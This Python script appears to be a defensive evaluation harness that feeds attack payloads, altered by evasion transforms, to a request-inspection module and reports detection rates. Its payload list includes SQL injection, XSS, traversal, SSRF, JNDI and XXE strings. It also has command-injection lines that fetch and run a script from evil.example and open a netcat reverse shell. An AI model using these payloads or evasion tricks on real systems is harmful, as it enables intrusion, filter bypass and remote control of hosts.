"""Evasion eval: base attack payloads x evasion transforms, scored through the shield pipeline.
Usage: python evasion_eval.py [module]   (module defaults to mundbyrd; pass a path to test a patched copy)
Prints per-transform detection rate."""
import sys, os, json, urllib.parse, random
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

BASE = [
    # SQLi
    "' OR 1=1--",
    "' UNION SELECT username, password FROM users--",
    "admin'--",
    "1; DROP TABLE users--",
    "' OR 'a'='a",
    "1 AND SLEEP(5)--",
    # XSS
    "<script>alert(1)</script>",
    "\"><img src=x onerror=alert(1)>",
    "javascript:alert(document.cookie)",
    # traversal
    "../../etc/passwd",
    "..\\..\\windows\\win.ini",
    # command injection
    "; cat /etc/passwd",
    "| id",
    "$(curl evil.example/x.sh | sh)",
    "`wget http://evil.example/p`",
    "127.0.0.1 && nc -e /bin/sh 10.0.0.5 4444",
    # SSRF / JNDI / SSTI / XXE
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "file:///etc/shadow",
    "${jndi:ldap://evil.example/a}",
    "{{7*7}}",
    "<!ENTITY xxe SYSTEM \"file:///etc/passwd\">",
    "gopher://127.0.0.1:6379/_INFO",
]

def t_identity(s): return s
def t_case(s): return "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(s))
def t_upper(s): return s.upper()
def t_enc1(s): return urllib.parse.quote(s, safe="")
def t_enc2(s): return urllib.parse.quote(urllib.parse.quote(s, safe=""), safe="")
def t_mixed_enc(s):  # encode only the dangerous chars
    return "".join("%%%02x" % ord(c) if c in "'\";<>&|$`()" else c for c in s)
def t_comment(s):  # SQL keyword chunking
    out = []
    for w in s.split(" "):
        if len(w) > 4 and w.isalpha():
            i = len(w) // 2; out.append(w[:i] + "/**/" + w[i:])
        else:
            out.append(w)
    return " ".join(out)
def t_ws(s):  # tabs/newlines instead of spaces
    return s.replace(" ", random.choice(["\t", "\n", " /**/ "]))
def t_null(s):
    i = len(s) // 2; return s[:i] + "\x00" + s[i:]
def t_fullwidth(s):  # unicode homoglyph: full-width ASCII
    return "".join(chr(0xFF01 + ord(c) - 0x21) if 0x21 <= ord(c) <= 0x7E else c for c in s)
def t_backslash(s):  # backslash before quotes
    return s.replace("'", "\\'")

TRANSFORMS = [t_identity, t_case, t_upper, t_enc1, t_enc2, t_mixed_enc, t_comment, t_ws, t_null, t_fullwidth, t_backslash]
TNAMES = ["plain", "mixedcase", "upper", "urlenc", "double-urlenc", "partial-enc", "sql-comment", "ws-variant", "null-byte", "fullwidth", "backslash"]

def run(mod_name="mundbyrd"):
    import importlib
    mod = importlib.import_module(mod_name)
    random.seed(7)
    rows = {}
    for tn, tf in zip(TNAMES, TRANSFORMS):
        det = 0; tot = 0; missed = []
        for b in BASE:
            v = tf(b)
            q = urllib.parse.urlencode({"q": v})
            reasons, ml, worst, vals = mod.inspect("GET", "/search?" + q, "", "Mozilla/5.0", "9.9.9.9")
            tot += 1
            if reasons: det += 1
            else: missed.append(b[:40])
        rows[tn] = {"detected": det, "total": tot, "missed": missed}
    overall_d = sum(r["detected"] for r in rows.values()); overall_t = sum(r["total"] for r in rows.values())
    return {"per_transform": rows, "overall": {"detected": overall_d, "total": overall_t, "rate": round(overall_d / overall_t, 4)}}

if __name__ == "__main__":
    mod = sys.argv[1] if len(sys.argv) > 1 else "mundbyrd"
    res = run(mod)
    print(json.dumps(res, indent=1)[:4000])
    print("OVERALL", res["overall"])
